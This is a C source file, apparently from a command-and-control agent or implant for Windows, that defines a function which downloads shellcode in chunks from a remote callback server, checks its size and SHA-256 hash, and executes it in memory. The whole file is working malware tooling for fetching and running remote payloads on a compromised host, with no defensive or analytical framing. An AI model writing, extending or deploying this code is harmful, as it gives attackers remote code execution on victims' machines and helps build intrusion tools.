#include "shellcode.h"

#include "chunk.h"
#include "protocol.h"
#include "sha256.h"
#include "config.h"

#include <windows.h>

#include <string.h>

#define SHELLCODE_ERROR_NONE 0U
#define SHELLCODE_ERROR_SIZE 1U
#define SHELLCODE_ERROR_ALLOCATE 2U
#define SHELLCODE_ERROR_PROTOCOL 3U
#define SHELLCODE_ERROR_INTEGRITY 4U

static bool digest_equal(const uint8_t *left, const uint8_t *right, size_t length)
{
    uint8_t difference = 0U;
    size_t index;
    for (index = 0U; index < length; ++index) {
        difference |= (uint8_t)(left[index] ^ right[index]);
    }
    return difference == 0U;
}

bool shellcode_fetch_and_run(agent_transport *transport,
                                   const uint8_t callback_uuid[UUID_SIZE],
                                   const agent_task *task,
                                   uint8_t *frame,
                                   size_t frame_capacity,
                                   uint8_t *response,
                                   size_t response_capacity,
                                   uint8_t digest[SHA256_SIZE],
                                   uint32_t *exit_code,
                                   uint32_t *error_code)
{
    uint8_t *code = NULL;
    sha256_state hash;
    uint64_t total_chunks64;
    uint32_t total_chunks;
    uint32_t chunk_number;
    uint64_t received = 0U;
    bool hash_ready = false;
    bool success = false;

    if (transport == NULL || callback_uuid == NULL || task == NULL ||
        frame == NULL || response == NULL || digest == NULL ||
        exit_code == NULL || error_code == NULL) {
        return false;
    }
    *exit_code = 0U;
    *error_code = SHELLCODE_ERROR_NONE;
    if (task->expected_size == 0U ||
        task->expected_size > (uint64_t)((size_t)-1)) {
        *error_code = SHELLCODE_ERROR_SIZE;
        return false;
    }
    total_chunks64 = task->expected_size / CHUNK_SIZE +
                     (task->expected_size % CHUNK_SIZE != 0U ? 1U : 0U);
    if (total_chunks64 == 0U || total_chunks64 > 0xffffffffULL) {
        *error_code = SHELLCODE_ERROR_SIZE;
        return false;
    }
    total_chunks = (uint32_t)total_chunks64;
    code = (uint8_t *)HeapAlloc(GetProcessHeap(), 0U,
                                (SIZE_T)task->expected_size);
    if (code == NULL) {
        *error_code = SHELLCODE_ERROR_ALLOCATE;
        return false;
    }
    ZeroMemory(&hash, sizeof(hash));
    if (!sha256_init(&hash)) {
        *error_code = SHELLCODE_ERROR_INTEGRITY;
        goto cleanup;
    }
    hash_ready = true;
    for (chunk_number = 1U; ; ++chunk_number) {
        uint32_t response_total = 0U;
        const uint8_t *chunk_data = NULL;
        uint16_t chunk_length = 0U;
        if (!chunk_receive(transport, callback_uuid, task, chunk_number,
                                 frame, frame_capacity, response,
                                 response_capacity, &response_total,
                                 &chunk_data, &chunk_length) ||
            response_total != total_chunks ||
            received + chunk_length > task->expected_size ||
            (chunk_number < total_chunks &&
             chunk_length != CHUNK_SIZE)) {
            *error_code = SHELLCODE_ERROR_PROTOCOL;
            goto cleanup;
        }
        memcpy(code + (size_t)received, chunk_data, chunk_length);
        if (!sha256_update(&hash, chunk_data, chunk_length)) {
            *error_code = SHELLCODE_ERROR_INTEGRITY;
            goto cleanup;
        }
        received += chunk_length;
        if (chunk_number == total_chunks) {
            break;
        }
    }
    if (received != task->expected_size ||
        !sha256_final(&hash, digest) ||
        !digest_equal(digest, task->expected_sha256, SHA256_SIZE)) {
        *error_code = SHELLCODE_ERROR_INTEGRITY;
        goto cleanup;
    }
    if (!shellcode_run_buffer(code, (size_t)task->expected_size,
                                    exit_code, error_code)) {
        goto cleanup;
    }
    success = true;

cleanup:
    if (hash_ready) {
        sha256_destroy(&hash);
    }
    if (code != NULL) {
        SecureZeroMemory(code, (SIZE_T)task->expected_size);
        HeapFree(GetProcessHeap(), 0U, code);
    }
    return success;
}